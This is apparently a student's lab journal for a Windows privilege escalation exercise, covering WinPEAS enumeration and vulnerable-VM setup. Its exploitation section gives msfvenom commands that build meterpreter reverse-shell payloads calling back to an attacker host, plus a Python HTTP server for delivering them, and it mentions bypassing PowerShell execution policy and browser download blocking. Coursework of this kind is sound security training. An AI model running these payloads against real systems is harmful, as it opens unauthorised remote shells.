## Lab Environment Setup

### Task 1: WinPEAS Enumeration
* Download the WinPEAS PowerShell script from the official GitHub repository on target system - Able to do with copy paste to bypass chrome blocking download
* Open an non-elevated Powershell prompt which is your “champuser” account
* Change to the directory of the WinPeas Powershell script file. - cd, ls
* Verify the file hash before execution
* Set the PowerShell execution policy so it bypasses the Current User. Do not enable global “Unrestricted” policies. Using “Bypass” is a technique used by threat actors to run scripts quickly. - Set-ExecutionPolicy cmdlet
*  Perform the step above before running the script below.
* Run WinPEAS and capture the output with a powershell pipe > output.txt

### Task 1: Tech Journal Deliverables 
* Screenshot of WinPEAS banner and initial execution
<img width="553" height="319" alt="{2804FF5E-E5BB-48FE-829E-7B17E65F8398}" src="https://github.com/user-attachments/assets/f3bc3388-1c6f-4cb9-b47d-bf9b84af2ea3" />

* Screenshot of the color-coded output summary
<img width="571" height="126" alt="{BFC6CA07-EF58-4251-A65A-59EC77C0F1C4}" src="https://github.com/user-attachments/assets/efa1c016-6da4-4569-a7d9-d8022bda7643" />

* Output file saved as winpeas_output_[yourname].txt
<img width="608" height="395" alt="{1676F166-AFC0-427C-A9D0-D702C491DC5D}" src="https://github.com/user-attachments/assets/bae0daaf-472c-4baa-94d2-fa85d2a7794b" />

* Document the command(s) used to run WinPEAS in your Tech Journal

### Questions to Answer:

* What hash algorithm does WinPEAS use for verification? What is the file hash?
* What does the RED/YELLOW/GREEN color coding indicate?
* How long did the full scan take? What factors affect scan duration?

### Task 2: Setup Vulnerable VM

* Download the winlocalpriv_escalation.zip file from Canvas. Password for the archive is: 
password
* Unzip the file and open an elevated Powershell prompt, change to the directory of the unzipped file.
* Run:
`
.\Setup-Lab.ps1 -BenignServicePath “./benign-service/benign-service.exe” -ExploitPayloadPath "exploit-payload/exploit-payload.exe" -LabUser "champuser"
`


### Task 2: Tech Journal Deliverables 
* Document the bypass method.
* Document the 10 vulnerabilities to explain how it elevates privileges. This should explain what specific weakness is being exploited.
* Provide links to  resources that show how to exploit the vulnerabilities.
* Write a short summary on how to exploit each vulnerability.
* Write a short summary on how to fix each vulnerability.



> Formatted with Claude

### Task 3: Skipped due to WinPEAS not working

### Task 4: Exploitation

#### On Kali: 

Creating the exe, svc, and msi rats:

* Run `msfvenom -p windows/meterpreter/reverse_tcp LHOST=<KALI_IP> LPORT=4444 -f exe > payload_exe.exe`
* Run `msfvenom -p windows/meterpreter/reverse_tcp LHOST=<KALI_IP> LPORT=5555 -f exe-service > payload_svc.exe`
* Run `msfvenom -p windows/meterpreter/reverse_tcp LHOST=<KALI_IP> LPORT=6666 -f msi > payload_installer.msi`

Transferring them to Windows Machine:

* Run `python3 -m http.server 8000`
* Navigate on your windows box to the Kali IP on port 8000 to download your files